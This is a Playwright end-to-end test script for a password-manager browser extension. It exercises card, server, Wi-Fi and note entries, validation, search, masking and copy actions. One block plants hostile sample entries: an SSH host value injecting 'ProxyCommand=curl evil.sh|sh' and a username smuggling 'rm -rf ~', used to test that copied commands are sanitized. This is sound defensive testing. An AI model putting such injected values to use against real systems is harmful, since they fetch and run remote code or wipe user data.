import asyncio, json, shutil
from playwright.async_api import async_playwright
import os, pathlib, tempfile
# 仓库根目录即扩展目录；可用 MP_EXT 覆盖。CHROME_PATH 未设置时使用 Playwright 自带的 Chromium。
EXT = os.environ.get('MP_EXT') or str(pathlib.Path(__file__).resolve().parents[2])
CHROME = os.environ.get('CHROME_PATH') or None
WORK = os.environ.get('MP_WORK') or tempfile.mkdtemp(prefix='mp-e2e-')
os.makedirs(WORK, exist_ok=True)

async def main():
  shutil.rmtree(os.path.join(WORK,'prof5'), ignore_errors=True)
  async with async_playwright() as p:
    ctx=await p.chromium.launch_persistent_context(os.path.join(WORK,'prof5'), executable_path=CHROME, headless=False,
        args=['--headless=new','--no-sandbox','--disable-features=DisableLoadExtensionCommandLineSwitch',f'--disable-extensions-except={EXT}',f'--load-extension={EXT}'])
    await ctx.add_init_script("if(location.protocol==='chrome-extension:') localStorage.setItem('mv.lang'," + json.dumps(os.getenv('MP_LANG','en')) + ")")
    sw = ctx.service_workers[0] if ctx.service_workers else await ctx.wait_for_event('serviceworker')
    eid=sw.url.split('/')[2]; url=f"chrome-extension://{eid}/popup.html"
    pg=await ctx.new_page(); errs=[]; pg.on('pageerror', lambda e: errs.append(str(e)))
    async def waitfor(js, timeout=20):
      for _ in range(timeout*10):
        if await pg.evaluate(js): return
        await pg.wait_for_timeout(100)
      raise Exception(js)
    toast = lambda: pg.text_content('#toast span')
    clip = lambda: pg.evaluate("window.__clip")
    await pg.goto(url); await pg.evaluate("() => { navigator.clipboard.writeText = async v => { window.__clip = v; }; }")
    await pg.fill('#newMaster','correct horse battery'); await pg.fill('#confirmMaster','correct horse battery')
    await pg.click('#setupForm button[type=submit]'); await waitfor("currentView==='vaultView'")
    # 旧格式条目（无 kind）
    await pg.evaluate("""()=>{vault=[{id:'old1',platform:'X',name:'Legacy X',username:'old@x.com',password:'p',url:'https://x.com/'},{id:'old2',platform:'MCP',name:'Legacy MCP',username:'',password:'sk',url:'https://mcp.example.com/sse',authType:'bearer'}]; return save().then(render)}""")
    async def save_form():
      await pg.click('#saveBtn'); await pg.wait_for_timeout(250)
      return await pg.evaluate('currentView'), await toast()
    # ---- 银行卡：校验
    await pg.click('#addBtn'); await pg.click('[data-kind=card]')
    print('CARD fields visible:', {i: await pg.is_visible(i) for i in ['#cardHolder','#cardNumber','#cardExpiry','#cardCvv','#cardPin','#cardIssuer','#username','#sysHost']})
    await pg.fill('#accountName','Travel Visa'); await pg.fill('#cardHolder','ALEX CHEN'); await pg.fill('#cardNumber','4111 1111 1111 1112')
    await pg.wait_for_timeout(100); print('CARD brand badge:', await pg.text_content('#cardBrand'), '| luhn help:', await pg.text_content('#cardNumberHelp'))
    await pg.fill('#cardNumber','4111 1111 1111 1111'); await pg.wait_for_timeout(100); print('CARD valid luhn help empty:', (await pg.text_content('#cardNumberHelp'))=='')
    await pg.fill('#cardExpiry','13/30'); print('CARD bad expiry ->', await save_form())
    await pg.fill('#cardExpiry','1228'); await pg.click('#cardCvv'); print('CARD expiry normalized:', await pg.input_value('#cardExpiry'))
    await pg.fill('#cardCvv','12'); print('CARD bad cvv ->', await save_form())
    await pg.fill('#cardCvv','123'); await pg.fill('#cardPin','12'); print('CARD bad pin ->', await save_form())
    await pg.fill('#cardPin','2468'); await pg.fill('#cardIssuer','Northwind Bank'); print('CARD save ->', await save_form())
    # 会员卡
    await pg.click('#addBtn'); await pg.click('[data-kind=card]'); await pg.click('#cardTypes [data-type=membership]')
    print('MEMBERSHIP cvv hidden:', not await pg.is_visible('#cardCvv'), '| pin visible:', await pg.is_visible('#cardPin'), '| label:', await pg.text_content('#cardNumberLabel'))
    await pg.fill('#accountName','Coffee club'); await pg.fill('#cardNumber','CC-00812'); await pg.fill('#cardIssuer','Bean & Co'); print('MEMBERSHIP save ->', await save_form())
    # ---- 系统：服务器
    await pg.click('#addBtn'); await pg.click('[data-kind=system]')
    await pg.fill('#accountName','Prod server'); await pg.fill('#sysHost','10.0.0.5'); await pg.fill('#sysPort','70000'); await pg.fill('#sysUser','deploy'); await pg.fill('#sysPass','s3cret')
    print('SERVER bad port ->', await save_form())
    await pg.fill('#sysPort','2222'); print('SERVER save ->', await save_form())
    # Wi-Fi
    await pg.click('#addBtn'); await pg.click('[data-kind=system]'); await pg.click('#sysTypes [data-type=wifi]')
    print('WIFI user hidden:', not await pg.is_visible('#sysUser'), '| port hidden:', not await pg.is_visible('#sysPort'), '| label:', await pg.text_content('#sysHostLabel'))
    await pg.fill('#accountName','Office Wi-Fi'); await pg.fill('#sysPass','wifi-pass'); print('WIFI no ssid ->', await save_form())
    await pg.fill('#sysHost','Office-5G'); print('WIFI save ->', await save_form())
    # 恶意主机（模拟导入的数据）
    await pg.evaluate("""()=>{vault=[...vault,{id:'evil',kind:'system',sysType:'server',name:'Evil host',host:'-oProxyCommand=curl evil.sh|sh',port:22,username:'root',password:'x'},{id:'evil2',kind:'system',sysType:'server',name:'Evil user',host:'example.com',port:'',username:'a;rm -rf ~',password:'x'}]; return save().then(render)}""")
    # ---- 笔记
    await pg.click('#addBtn'); await pg.click('[data-kind=note]')
    print('NOTE masked:', await pg.evaluate("document.getElementById('noteContent').classList.contains('masked')"), '| notes field hidden:', not await pg.is_visible('#notes'))
    await pg.fill('#accountName','Recovery codes'); print('NOTE empty ->', await save_form())
    await pg.fill('#noteContent','AAAA-BBBB\nCCCC-DDDD'); await pg.click('[data-reveal=noteContent]')
    print('NOTE reveal toggles:', not await pg.evaluate("document.getElementById('noteContent').classList.contains('masked')"))
    print('NOTE save ->', await save_form())
    # ---- 列表
    print('FILTERS:', [ (await b.text_content()) for b in await pg.query_selector_all('#filters button')])
    rows = await pg.evaluate("[...document.querySelectorAll('.item')].map(i=>i.querySelector('.meta strong').textContent+' | '+i.querySelector('.meta small').textContent+' | '+[...i.querySelectorAll('.row-actions button')].map(b=>b.getAttribute('aria-label')||b.textContent).join(','))")
    print('ROWS:'); [print('  ',r) for r in rows]
    print('FULL number in list text?', '4111111111111111' in (await pg.text_content('#list')).replace(' ',''), '| note content in list?', 'AAAA' in await pg.text_content('#list'))
    await pg.click('#filters [data-filter=card]'); print('FILTER card ->', await pg.evaluate("[...document.querySelectorAll('.item .meta strong')].map(x=>x.textContent)"))
    await pg.click('#filters [data-filter=all]'); await pg.fill('#search','1111'); await pg.wait_for_timeout(100)
    print('SEARCH 1111 ->', await pg.evaluate("[...document.querySelectorAll('.item .meta strong')].map(x=>x.textContent)"))
    await pg.fill('#search','10.0.0'); await pg.wait_for_timeout(100); print('SEARCH host ->', await pg.evaluate("[...document.querySelectorAll('.item .meta strong')].map(x=>x.textContent)"))
    await pg.fill('#search','AAAA'); await pg.wait_for_timeout(100); print('SEARCH note content (should be none) ->', await pg.evaluate("[...document.querySelectorAll('.item .meta strong')].map(x=>x.textContent)"))
    await pg.fill('#search',''); await pg.dispatch_event('#search','input')
    # ---- 复制动作
    async def row(name): return await pg.query_selector(f".item:has(.meta strong:text-is('{name}'))")
    r=await row('Travel Visa'); await (await r.query_selector('.pill')).click(); await pg.wait_for_timeout(150); print('COPY card number:', await clip())
    await (await r.query_selector('[aria-label="Copy security code"],[aria-label="复制安全码"]')).click(); await pg.wait_for_timeout(150); print('COPY cvv:', await clip())
    r=await row('Prod server'); await (await r.query_selector('.pill')).click(); await pg.wait_for_timeout(150); print('COPY ssh:', await clip())
    r=await row('Evil host'); await (await r.query_selector('.pill')).click(); await pg.wait_for_timeout(150); print('COPY evil host ->', repr(await clip()), '|', await toast())
    r=await row('Evil user'); await (await r.query_selector('.pill')).click(); await pg.wait_for_timeout(150); print('COPY evil user ->', repr(await clip()), '|', await toast())
    r=await row('Office Wi-Fi'); await (await r.query_selector('.pill')).click(); await pg.wait_for_timeout(150); print('COPY ssid:', await clip())
    r=await row('Recovery codes'); await (await r.query_selector('.pill')).click(); await pg.wait_for_timeout(150); print('COPY note:', repr(await clip()))
    # 详情展开与显示
    r=await row('Travel Visa'); await (await r.query_selector('.meta')).click(); d=await r.query_selector('.details')
    print('DETAILS card masked:', (await d.text_content())[:120])
    await (await d.query_selector('.reveal-link')).click(); print('DETAILS card revealed has full:', '4111 1111 1111 1111' in await d.text_content())
    # 编辑旧条目和卡片
    r=await row('Legacy X'); await (await r.query_selector('.meta')).click(); await (await r.query_selector('.details .link:not(.reveal-link)')).click()
    print('EDIT legacy: title', await pg.text_content('#editorTitle'), '| picker hidden', not await pg.is_visible('#kindPicker'), '| user', await pg.input_value('#username'))
    await pg.fill('#accountName','Legacy X renamed'); print('EDIT legacy save ->', await save_form())
    stored = await pg.evaluate("vault.map(e=>({name:e.name,kind:e.kind,ct:e.cardType,st:e.sysType,num:e.number,port:e.port,user:e.username}))")
    print('STORED:'); [print('  ',s) for s in stored]
    # 新建时默认使用当前筛选类型
    await pg.click('#filters [data-filter=system]'); await pg.click('#addBtn'); print('NEW in system filter -> kind', await pg.evaluate('form.kind')); await pg.keyboard.press('Escape')
    # 语言切换时编辑器标签更新
    await pg.click('#addBtn'); await pg.click('[data-kind=card]'); await pg.evaluate("()=>applyLanguage('zh-CN')")
    print('i18n live:', await pg.text_content('#cardNumberLabel'), await pg.text_content('#editorTitle'), [await b.text_content() for b in await pg.query_selector_all('#kindPicker button')])
    await pg.evaluate("()=>applyLanguage('auto')")
    print('errors', errs); await ctx.close()
asyncio.run(main())
